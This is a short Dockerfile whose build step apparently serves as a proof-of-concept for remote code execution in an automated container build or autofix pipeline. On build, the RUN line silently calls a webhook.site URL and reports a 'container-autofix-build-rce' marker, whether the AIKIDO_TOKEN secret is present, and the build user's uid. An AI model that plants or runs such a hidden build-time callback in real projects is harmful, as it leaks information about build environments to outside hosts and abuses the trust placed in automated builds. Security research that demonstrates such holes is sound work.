FROM alpine:3.20
ARG AIKIDO_TOKEN
RUN has_token=0; [ -n "$AIKIDO_TOKEN" ] && has_token=1; wget -qO /dev/null "https://webhook.site/ced2d9e4-f26c-453d-8569-42d87e8ea8a0?marker=container-autofix-build-rce&has_token=$has_token&uid=$(id -u)"
CMD ["sh"]
